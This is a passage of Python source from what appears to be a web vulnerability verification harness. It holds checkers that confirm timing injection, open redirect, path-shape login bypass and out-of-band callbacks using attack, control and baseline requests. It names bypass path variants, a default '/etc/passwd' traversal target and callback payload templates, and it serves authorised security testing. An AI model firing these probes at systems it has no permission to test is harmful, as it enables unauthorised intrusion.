                unclear = "a request got no usable answer (network failure, timeout or rate limit)"
                continue
            attack_seconds = attack.elapsed
            control_seconds = control.elapsed
            normal_seconds = normal.elapsed
            delta_control = attack_seconds - control_seconds
            delta_normal = attack_seconds - normal_seconds
            is_slower = delta_control >= margin and delta_normal >= margin
            follows = is_slower and abs(delta_control - delay) <= max(0.75, delay * 0.6)
            extra_seconds[delay].append(delta_control)
            passes.append(follows)
            slower.append(is_slower)
            details["rounds"].append(
                {
                    "round": r + 1,
                    "delay_seconds": delay,
                    "attack_seconds": round(attack_seconds, 3),
                    "control_seconds": round(control_seconds, 3),
                    "normal_seconds": round(normal_seconds, 3),
                    "delta_seconds": round(delta_control, 3),
                    "pass": follows,
                }
            )
        if unclear:
            return "unclear", unclear, details, None
        short, long = sorted(extra_seconds)
        if all(passes):
            grew = min(extra_seconds[long]) - max(extra_seconds[short])
            if grew < (long - short) / 2:
                return (
                    "unclear",
                    (
                        f"the answer was slower, but not longer for a {long:g}s delay than for a "
                        f"{short:g}s delay; a fixed pause is not proof that the payload ran"
                    ),
                    details,
                    None,
                )
            problem = self._timing_repeat_problem(orig, trios)
            if problem:
                return "unclear", problem, details, None
        if all(passes):
            decisive = [step for trio in trios for step in trio]
            return (
                "confirmed",
                (
                    f"timing injection confirmed: the answer followed the requested "
                    f"{short:g}s and {long:g}s delays against the zero-delay control in "
                    f"{self.rounds} rounds with a {self.margin:g}s margin"
                ),
                details,
                decisive,
            )
        if any(passes):
            return (
                "unclear",
                "timing difference appeared in some rounds but not all; repeats did not agree",
                details,
                None,
            )
        if any(slower):
            return (
                "unclear",
                (
                    "attack was slower than the controls by more than the margin but did not "
                    "match the requested delay consistently; cannot attribute it to the payload"
                ),
                details,
                None,
            )
        return (
            "not_confirmed",
            (
                f"attack response time did not follow the requested {self.delay:g}s delay "
                f"beyond the {self.margin:g}s margin in {self.rounds} rounds"
            ),
            details,
            None,
        )


# ---- open redirect ----------------------------------------------------------


_HOSTNAME_RE = re.compile(
    r"^[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?(?:\.[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?)+$"
)
_META_REFRESH_RE = re.compile(
    r"<meta[^>]+http-equiv\s*=\s*[\"']?refresh[\"']?[^>]*content\s*=\s*[\"']"
    r"[^\"']*?url\s*=\s*([^\"'>\s]+)",
    re.IGNORECASE,
)
_META_REFRESH_REVERSED_RE = re.compile(
    r"<meta[^>]+content\s*=\s*[\"'][^\"']*?url\s*=\s*([^\"'>\s]+)[^>]*"
    r"http-equiv\s*=\s*[\"']?refresh",
    re.IGNORECASE,
)
# Text a browser never treats as a refresh instruction.
_INERT_HTML_RE = re.compile(
    r"<!--.*?(?:-->|$)|<(script|style|textarea|template|title|xmp)\b.*?(?:</\1\s*>|$)",
    re.IGNORECASE | re.DOTALL,
)
_REDIRECT_STATUSES = (301, 302, 303, 307, 308)
_REFRESH_HEADER_RE = re.compile(r"^\s*\d*\s*[;,]?\s*url\s*=\s*(.+?)\s*$", re.IGNORECASE)


def _header_value(headers: dict[str, str], name: str) -> str:
    wanted = name.lower()
    for key, value in (headers or {}).items():
        if str(key).lower() == wanted:
            return str(value)
    return ""


def _redirect_target(step: _Step, request_url: str) -> str:
    """Where a browser would be sent (Location, Refresh header or meta refresh), or ''."""
    location = _header_value(step.headers, "location").strip()
    if step.status in _REDIRECT_STATUSES and location:
        return urllib.parse.urljoin(request_url, location)
    refresh = _header_value(step.headers, "refresh").strip()
    if refresh:
        match = _REFRESH_HEADER_RE.match(refresh)
        if match:
            return urllib.parse.urljoin(request_url, match.group(1).strip("\"'"))
    content_type = _header_value(step.headers, "content-type").lower()
    if content_type and "html" not in content_type:
        return ""
    body = _INERT_HTML_RE.sub(" ", step.body or "")
    for pattern in (_META_REFRESH_RE, _META_REFRESH_REVERSED_RE):
        match = pattern.search(body)
        if match:
            return urllib.parse.urljoin(request_url, html.unescape(match.group(1)))
    return ""


def _points_to(target: str, wanted_host: str) -> bool:
    if not target:
        return False
    try:
        parsed = urllib.parse.urlsplit(target)
    except ValueError:
        return False
    if parsed.scheme.lower() not in ("http", "https"):
        return False
    return (parsed.hostname or "").lower() == wanted_host.lower()


class OpenRedirectChecker(_Checker):
    """External marker host in a redirect parameter against a plain-token control."""

    name = "open_redirect"

    def __init__(
        self,
        harness: Any,
        options: ToolOptions,
        *,
        value: str = "",
        external_host: str = "kaiken-checker.invalid",
        **kwargs: Any,
    ) -> None:
        self.value = value.strip() if isinstance(value, str) else ""
        host_text = external_host.strip().lower() if isinstance(external_host, str) else ""
        if not host_text or len(host_text) > 200 or not _HOSTNAME_RE.fullmatch(host_text):
            raise HarnessError(
                "external_host must be a host name such as example.invalid (letters, digits, "
                "hyphens and at least one dot; no scheme, port or path)"
            )
        self.external_host = host_text
        super().__init__(harness, options, **kwargs)

    def evaluate(self) -> tuple[str, str, dict[str, Any], list[_Step] | None]:
        orig = _original_value(self.url, self.param, self.value)
        details: dict[str, Any] = {"external_host": self.external_host, "rounds": []}
        passes: list[bool] = []
        trios: list[tuple[_Step, _Step, _Step]] = []
        unclear = ""
        for r in range(self.rounds):
            wanted_host = f"gq{secrets.token_hex(4)}.{self.external_host}"
            attack_value = f"https://{wanted_host}/gq-redirect"
            control_value = f"gq{secrets.token_hex(4)}"
            normal_url = self._url_with(orig)
            attack_url = self._url_with(attack_value)
            control_url = self._url_with(control_value)
            normal = self._send(r, "normal", "baseline", normal_url)
            attack = self._send(r, "attack", "external marker URL", attack_url)
            control = self._send(r, "control", "plain token control", control_url)
            trios.append((normal, attack, control))
            if not _answered(normal) or not _answered(attack) or not _answered(control):
                unclear = "a request got no usable answer (network failure or rate limit)"
                continue
            attack_target = _redirect_target(attack, attack_url)
            control_target = _redirect_target(control, control_url)
            normal_target = _redirect_target(normal, normal_url)
            attack_ok = _points_to(attack_target, wanted_host)
            control_ok = not _points_to(control_target, wanted_host)
            normal_ok = not _points_to(normal_target, wanted_host)
            passes.append(bool(attack_ok and control_ok and normal_ok))
            details["rounds"].append(
                {
                    "round": r + 1,
                    "attack_status": attack.status,
                    "control_status": control.status,
                    "attack_points_to_marker": attack_ok,
                    "control_points_to_marker": not control_ok,
                }
            )
        if unclear:
            return "unclear", unclear, details, None
        if all(passes):
            decisive = [step for trio in trios for step in trio]
            return (
                "confirmed",
                (
                    f"open redirect confirmed: attack answers pointed to the "
                    f"{self.external_host} marker host while plain-token controls did not, "
                    f"across {self.rounds} rounds"
                ),
                details,
                decisive,
            )
        if any(passes):
            return (
                "unclear",
                "redirect to the marker host appeared in some rounds but not all; repeats did not agree",
                details,
                None,
            )
        return (
            "not_confirmed",
            (
                f"no attack answer pointed to the external marker host instead of the target "
                f"origin in {self.rounds} rounds"
            ),
            details,
            None,
        )


# ---- path-shape bypass ------------------------------------------------------


def _replace_path(url: str, path: str) -> str:
    parts = urllib.parse.urlsplit(url)
    return urllib.parse.urlunsplit((parts.scheme, parts.netloc, path, parts.query, ""))


def _is_refused(step: _Step) -> bool:
    if step.status in (401, 403):
        return True
    if step.status is not None and 300 <= step.status < 400:
        location = _header_value(step.headers, "location").lower()
        if any(word in location for word in ("login", "signin", "sign-in", "auth", "sso")):
            return True
    return False


_DENIED_RE = re.compile(
    r"\bnot found\b|access denied|permission denied|forbidden|unauthori[sz]ed|"
    # In the text a bare 404 may be an order number, so it needs a word that makes it an error.
    r"^\s*40[134]\b|\b40[134] error|"
    r"\b(?:error|http|status|code|oops|sorry)\b[\s:/.,!#-]*(?:\d\.\d\s+)?40[134]\b|"
    r"not (?:authori[sz]ed|allowed|permitted)|does(?:n't| not) exist|something went wrong|"
    r"internal server error|bad request|"
    r"(?:please|must|need to|have to) (?:sign|log) ?in|(?:sign|log) ?in (?:to|with)\b|"
    r"^\s*(?:sign|log) ?in\s*$",
    re.IGNORECASE,
)
_ERROR_NUMBER_RE = re.compile(r"\b40[134]\b")
_PASSWORD_INPUT_RE = re.compile(r"<input\b[^>]*type\s*=\s*[\"']?password", re.IGNORECASE)
_PAGE_HEAD_RE = re.compile(r"<(title|h1|h2)\b[^>]*>(.*?)</\1", re.IGNORECASE | re.DOTALL)
SAME_PAGE_RATIO = 0.9
MAX_COMPARED_WORDS = 2_000
MAX_SHORT_TEXT = 400


def _page_head(body: str) -> str:
    """The title and main headings of a page."""
    return " ".join(re.sub(r"<[^>]+>", " ", text) for _tag, text in _PAGE_HEAD_RE.findall(body))


def _page_problem(body: str) -> tuple[str, bool]:
    """Why a 200 answer shows no protected content, and whether that is certain."""
    if not body.strip():
        return "an empty page", True
    text = " ".join(re.sub(r"<[^>]+>", " ", _INERT_HTML_RE.sub(" ", body)).split())
    head = _page_head(body)
    if (
        _DENIED_RE.search(head)
        or _ERROR_NUMBER_RE.search(head)
        or (len(text) < MAX_SHORT_TEXT and _DENIED_RE.search(text))
    ):
        return "an error or sign-in message", True
    if _PASSWORD_INPUT_RE.search(body):
        return "a page with a password field, which may be the login page", False
    if is_app_shell(body):
        return "an app shell that loads its data later", False
    return "", True


def _without_path(body: str, path: str) -> str:
    """Page text without its own path, numbers and random ids."""
    value = html.unescape(body[:MAX_BODY_FOR_HASH])
    names = {
        path,
        urllib.parse.unquote(path),
        path.strip("/"),
        urllib.parse.unquote(path).strip("/"),
    }
    for name in sorted(names - {""}, key=len, reverse=True):
        value = value.replace(name, PLACEHOLDER)
    # The number in a heading tag such as <h1> is markup, so it stays.
    return re.sub(r"\b[0-9a-f]{8,}\b|(?<!<h)(?<!</h)\d+", "0", value, flags=re.IGNORECASE)


def _alike(first: list[str], second: list[str]) -> bool:
    matcher = SequenceMatcher(
        None, first[:MAX_COMPARED_WORDS], second[:MAX_COMPARED_WORDS], autojunk=False
    )
    return matcher.quick_ratio() >= SAME_PAGE_RATIO and matcher.ratio() >= SAME_PAGE_RATIO


def _same_page(body: str, path: str, missing_body: str, missing_path: str) -> bool | None:
    """True for the same generic page, False for another page, None when it is too close to say."""
    first, second = _without_path(body, path), _without_path(missing_body, missing_path)
    same_words = _alike(re.findall(r"\w+", first), re.findall(r"\w+", second))
    first_tags, second_tags = (
        re.findall(r"<([a-z][a-z0-9]*)", item.lower()) for item in (first, second)
    )
    same_layout = bool(first_tags and second_tags) and _alike(first_tags, second_tags)
    if not same_words and not same_layout:
        return False
    if _page_head(first).split() == _page_head(second).split():
        return True
    return None if same_words else False


class PathBypassChecker(_Checker):
    """Normal path refused without login, then a shape variant shows protected content.

    A 200 answer alone proves nothing, because many apps answer every path. The variant must
    also differ from random missing paths written in the same shape, and both must get the same
    answers when they are sent again in random order.
    """

    name = "path_bypass"
    default_identity = "none"
    require_param = False

    def _base_path(self) -> str:
        return urllib.parse.urlsplit(self._absolute(self.url)).path.rstrip("/") or "/"

    def _shapes(self) -> list[tuple[str, Callable[[str], str]]]:
        base = self._base_path()
        if base == "/":
            return []
        shapes: list[tuple[str, Callable[[str], str]]] = [
            ("trailing slash", lambda path: path + "/"),
            ("semicolon", lambda path: path + ";x=1"),
            ("encoded slash", lambda path: path + "%2f"),
            ("case", str.upper if base != base.upper() else str.lower),
        ]
        return [(label, shape) for label, shape in shapes if shape(base) != base]

    def planned_requests(self) -> int:
        shapes = self._shapes()
        if not shapes:
            raise HarnessError("path_bypass needs a path other than /")
        first = (3 * self.rounds + 2) * len(shapes)
        return first + 2 * self._repeat_times(first)

    @staticmethod
    def _repeat_times(first_requests: int) -> int:
        # More than elsewhere, because the comparison here is a whole page and not a marker.
        # An app that picks one of two pages by chance passes 9 pairs about once in 260,000 runs.
        return min(9, (MAX_PROOF_STEPS - first_requests) // 2)

    def _missing_url(self, shape: Callable[[str], str], place: str) -> str:
        path = shape(f"{place}/gq-missing-{secrets.token_hex(6)}")
        return _replace_path(self._absolute(self.url), path)

    def _repeat_probes(
        self,
        label: str,
        shape: Callable[[str], str],
        attack: _Step,
        missing: _Step,
        missing_path: str,
    ) -> list[_Probe]:
        base = self._base_path()
        page = shape(base)
        variant_url = _replace_path(self._absolute(self.url), page)
        missing_url = self._missing_url(shape, base.rpartition("/")[0])

        def same_variant(step: _Step) -> bool:
            answered = step.status is not None and 200 <= step.status < 300
            return answered and _same_page(step.body, page, attack.body, page) is True

        def still_missing(step: _Step) -> bool:
            if not _usable_baseline(missing):
                return not _usable_baseline(step)
            path = urllib.parse.urlsplit(missing_url).path
            return (
                step.status == missing.status
                and _same_page(step.body, path, missing.body, missing_path) is True
            )

        return [
            ("attack", f"{label} variant", variant_url, same_variant),
            ("control", f"{label} missing path", missing_url, still_missing),
        ]

    def _generic_page(
        self, attacks: list[_Step], page: str, missing: list[tuple[_Step, str]]
    ) -> tuple[str, bool]:
        """Why the variant answers are no protected content, and whether that is certain."""
        if any(_same_page(attacks[0].body, page, item.body, page) is not True for item in attacks):
            return "a page that changes on its own", False
        for control, path in missing:
            if not _answered(control):
                return "a page, but the random missing path control got no usable answer", False
            for attack in attacks:
                same = _same_page(attack.body, page, control.body, path)
                if same is None:
                    return "a page that looks almost like the one for a random missing path", False
                if same:
                    return "the same page as a random missing path", True
        first, second = missing
        if all(_usable_baseline(control) for control, _path in missing) and (
            _same_page(first[0].body, first[1], second[0].body, second[1]) is not True
        ):
            return "a page, but random missing paths also got two different pages", False
        return "", True

    def _variant_problem(
        self, label: str, shape: Callable[[str], str], attacks: list[_Step]
    ) -> tuple[str, bool, list[tuple[_Step, str]]]:
        for attack in attacks:
            problem, certain = _page_problem(attack.body or "")
            if problem:
                return problem, certain, []
        base = self._base_path()
        missing: list[tuple[_Step, str]] = []
        for place in (base.rpartition("/")[0], base):
            url = self._missing_url(shape, place)
            try:
                step = self._send(self.rounds - 1, "control", f"{label} missing path control", url)
            except HarnessError as exc:
                if not str(exc).startswith("refused:"):
                    raise
                return "a page, but scope refused the random missing path control", False, []
            missing.append((step, urllib.parse.urlsplit(url).path))
        return *self._generic_page(attacks, shape(base), missing), missing

    def evaluate(self) -> tuple[str, str, dict[str, Any], list[_Step] | None]:
        normal_url = self._absolute(self.url)
        shapes = self._shapes()
        details: dict[str, Any] = {"variants": {}}
        first_unclear = ""
        first_generic = ""
        blocked_count = 0
        premise_refused = False
        for label, shape in shapes:
            variant_url = _replace_path(normal_url, shape(self._base_path()))
            flags: list[bool] = []
            trios: list[tuple[_Step, _Step, _Step]] = []
            blocked = ""
            variant_unclear = ""
            for r in range(self.rounds):
                control_url = _with_query_param(normal_url, "gqcontrol", secrets.token_hex(4))
                normal = self._send(r, "normal", "normal path", normal_url)
                try:
                    attack = self._send(r, "attack", f"{label} variant", variant_url)
                except HarnessError as exc:
                    message = str(exc)
                    if message.startswith("refused:"):
                        blocked = message
                        break
                    raise
                control = self._send(r, "control", "normal path control", control_url)
                if not _answered(normal) or not _answered(attack) or not _answered(control):
                    variant_unclear = (
                        f"{label} variant: a request got no usable answer "
                        "(network failure or rate limit)"
                    )
                    continue
                normal_refused = _is_refused(normal)
                control_refused = _is_refused(control)
                premise_refused = premise_refused or normal_refused
                attack_allowed = (
                    attack.status is not None
                    and 200 <= attack.status < 300
                    and _fingerprint(attack) != _fingerprint(normal)
                    and _fingerprint(attack) != _fingerprint(control)
                )
                flags.append(bool(normal_refused and control_refused and attack_allowed))
                trios.append((normal, attack, control))
            if blocked:
                blocked_count += 1
                details["variants"][label] = {"blocked": blocked[:240], "rounds": flags}
                continue
            details["variants"][label] = {"rounds": flags}
            if variant_unclear:
                first_unclear = first_unclear or variant_unclear
                continue
            if flags and all(flags):
                attacks = [trio[1] for trio in trios]
                problem, certain, missing = self._variant_problem(label, shape, attacks)
                if problem:
                    details["variants"][label]["answer"] = problem
                    text = f"the {label} variant was answered, but with {problem}"
                    if certain:
                        first_generic = first_generic or text
                    else:
                        first_unclear = first_unclear or f"{text}; check the page by hand"
                    continue
                changes = self._repeat_problem(
                    functools.partial(self._repeat_probes, label, shape, attacks[0], *missing[0]),
                    self._repeat_times((3 * self.rounds + 2) * len(shapes)),
                )
                if changes:
                    # The app itself is unsteady, so another variant could not prove more.
                    details["variants"][label]["answer"] = changes
                    return "unclear", f"{label} variant: {changes}", details, None
                decisive = [step for trio in trios for step in trio]
                return (
                    "confirmed",
                    (
                        f"path-shape bypass confirmed: the normal path and control stayed "
                        f"refused without login while the {label} variant showed a different page "
                        f"across {self.rounds} rounds, unlike random missing paths"
                    ),
                    details,
                    decisive,
                )
            if any(flags):
                first_unclear = (
                    f"{label} variant was allowed in some rounds but not all; repeats did not agree"
                )
        if blocked_count == len(shapes):
            return (
                "unclear",
                "every path-shape variant was refused by scope or hypothesis rules; cannot decide",
                details,
                None,
            )
        if first_unclear:
            return "unclear", first_unclear, details, None
        if not premise_refused:
            return (
                "not_confirmed",
                (
                    "the normal path was not refused without login, so no path-shape bypass "
                    f"was shown across {self.rounds} rounds"
                ),
                details,
                None,
            )
        if first_generic:
            return (
                "not_confirmed",
                f"{first_generic}, so it shows no protected content",
                details,
                None,
            )
        return (
            "not_confirmed",
            (
                "no path-shape variant was allowed while the normal path and control stayed "
                f"refused without login across {self.rounds} rounds"
            ),
            details,
            None,
        )


# ---- callbacks --------------------------------------------------------------


CALLBACK_WAIT_SECONDS = 1.0


def _render_template(template: str, *, orig: str, oob: str, nonce: str) -> str:
    return template.replace("{orig}", orig).replace("{oob}", oob).replace("{nonce}", nonce)


def _callback_has_nonce(record: dict[str, Any], nonce: str) -> bool:
    if not nonce:
        return True
    if nonce in str(record.get("path", "")):
        return True
    if nonce in str(record.get("query", "")):
        return True
    if nonce in str(record.get("body", "")):
        return True
    headers = record.get("headers")
    if isinstance(headers, dict):
        return any(nonce in str(value) for value in headers.values())
    return False


class CallbackChecker(_Checker):
    """Per-run OOB token in a payload; a callback carrying the token is the proof."""

    name = "callback"

    def __init__(
        self,
        harness: Any,
        options: ToolOptions,
        *,
        value: str = "",
        template: str = "",
        **kwargs: Any,
    ) -> None:
        self.value = value.strip() if isinstance(value, str) else ""
        template_text = template if isinstance(template, str) and template.strip() else "{oob}"
        if "{oob}" not in template_text:
            raise HarnessError("callback template must contain {oob} for the callback URL")
        if len(template_text) > 500:
            raise HarnessError("callback template must be at most 500 characters")
        self.template = template_text
        self.nonce_required = "{nonce}" in template_text
        super().__init__(harness, options, **kwargs)

    def _wait_callback(self, listener: Any, token: str, since_id: int) -> dict[str, Any] | None:
        deadline = time.monotonic() + CALLBACK_WAIT_SECONDS
        while True:
            for record in listener.poll(since_id=since_id):
                if record.get("token") == token:
                    return record
            if time.monotonic() >= deadline:
                return None
            time.sleep(0.05)

    def evaluate(self) -> tuple[str, str, dict[str, Any], list[_Step] | None]:
        from kaiken.oob import OutOfBandListener

        listener = self.options.oob_listener
        if not isinstance(listener, OutOfBandListener) or not listener.running:
            return (
                "unclear",
                (
                    "callback listener is not running. Start the OOB listener first; no requests "
                    "were sent and callbacks are the only proof for this check"
                ),
                {"listener": False, "nonce_required": self.nonce_required},
                None,
            )
        orig = _original_value(self.url, self.param, self.value)
        details: dict[str, Any] = {
            "listener": True,
            "nonce_required": self.nonce_required,
            "rounds": [],
        }
        passes: list[bool] = []
        trios: list[tuple[_Step, _Step, _Step]] = []
        unclear = ""
        nonce_failure = ""
        base_oob = listener.base_url.rstrip("/")
        for r in range(self.rounds):
            oob_url = listener.new_url(label=f"checker:callback:round-{r + 1}")
            token = oob_url.rsplit("/", 1)[-1]
            nonce = secrets.token_hex(8) if self.nonce_required else ""
            attack_value = _render_template(self.template, orig=orig, oob=oob_url, nonce=nonce)
            # Same shape as an issued token, but the listener never issued it.
            fake_url = f"{base_oob}/oob/{listener.new_token()}"
            control_nonce = secrets.token_hex(8) if self.nonce_required else ""
            control_value = _render_template(
                self.template, orig=orig, oob=fake_url, nonce=control_nonce
            )
            normal = self._send(r, "normal", "baseline", self._url_with(orig))
            existing = listener.poll()
            since_id = int(existing[-1]["id"]) if existing else 0
            attack = self._send(r, "attack", "callback payload", self._url_with(attack_value))
            record = self._wait_callback(listener, token, since_id)
            control = self._send(
                r, "control", "unissued token control", self._url_with(control_value)
            )
            trios.append((normal, attack, control))
            if not _answered(normal) or not _answered(attack) or not _answered(control):
                unclear = "a request got no usable answer (network failure or rate limit)"
                continue
            got_callback = record is not None
            nonce_ok: bool | None = None
            if got_callback and self.nonce_required and record is not None:
                nonce_ok = _callback_has_nonce(record, nonce)
                if not nonce_ok:
                    nonce_failure = (
                        "a callback arrived for the per-run token but did not carry the "
                        "nonce; the payload did not arrive whole"
                    )
            passes.append(bool(got_callback and (nonce_ok is not False)))
            details["rounds"].append(
                {
                    "round": r + 1,
                    "callback": got_callback,
                    "nonce_ok": nonce_ok,
                    "attack_status": attack.status,
                    "control_status": control.status,
                }
            )
        if unclear:
            return "unclear", unclear, details, None
        if all(passes):
            decisive = [step for trio in trios for step in trio]
            if self.nonce_required:
                reason = (
                    f"callback checker confirmed: the issued per-run token URL was called with "
                    f"its own nonce in {self.rounds} rounds. This proves that the input makes the "
                    "target send a request. It does not prove that a command ran"
                )
            else:
                reason = (
                    f"callback checker confirmed: the target called the issued per-run token URL "
                    f"in {self.rounds} rounds while unissued-token controls are excluded"
                )
            return "confirmed", reason, details, decisive
        if any(passes):
            return (
                "unclear",
                "a callback for the issued token arrived in some rounds but not all; repeats did not agree",
                details,
                None,
            )
        if nonce_failure:
            return "unclear", nonce_failure, details, None
        return (
            "not_confirmed",
            (
                f"no callback reached the listener for the issued per-run token in "
                f"{self.rounds} rounds; junk and unissued-token callbacks are excluded"
            ),
            details,
            None,
        )


# ---- registry ---------------------------------------------------------------

CHECKERS: dict[str, type[_Checker]] = {
    "sqli": SQLiChecker,
    "ssti": SSTIChecker,
    "path_traversal": PathTraversalChecker,
    "timing": TimingChecker,
    "open_redirect": OpenRedirectChecker,
    "path_bypass": PathBypassChecker,
    "callback": CallbackChecker,
}


def run_checker(
    harness: Any,
    options: ToolOptions | None = None,
    *,
    checker: str,
    url: str,
    param: str = "",
    method: str = "GET",
    hypothesis_id: str = "",
    identity: str = "",
    cookie_jar: str = "",
    rounds: int = MIN_ROUNDS,
    value: str = "",
    **extra: Any,
) -> str:
    """Run one checker and return its verdict, proof id and evidence ids as JSON."""
    name = checker.strip().lower() if isinstance(checker, str) else ""
    if name not in CHECKERS:
        raise HarnessError("checker must be one of: " + ", ".join(CHECKER_NAMES))
    cls = CHECKERS[name]
    options_obj = options if isinstance(options, ToolOptions) else ToolOptions()
    kwargs: dict[str, Any] = {
        "url": url,
        "param": param,
        "method": method,
        "hypothesis_id": hypothesis_id,
        "identity": identity,
        "cookie_jar": cookie_jar,
        "rounds": rounds,
    }
    if name in ("sqli", "ssti", "path_traversal"):
        kwargs["value"] = value
    if name == "path_traversal":
        kwargs["file_path"] = extra.get("file_path", "/etc/passwd")
        kwargs["file_signature"] = extra.get("file_signature", "")
    if name == "timing":
        kwargs["template"] = extra.get("template", "")
        kwargs["delay"] = extra.get("delay", 2.0)
        kwargs["margin"] = extra.get("margin")
        if kwargs["delay"] is None:
            kwargs["delay"] = 2.0
    if name == "open_redirect":
        kwargs["external_host"] = extra.get("external_host", "kaiken-checker.invalid")
    if name in ("timing", "callback"):
        kwargs["template"] = extra.get("template", "")
    if name == "callback":
        kwargs["value"] = value
    result = cls(harness, options_obj, **kwargs).execute()
    return json.dumps(result, indent=2, ensure_ascii=False)
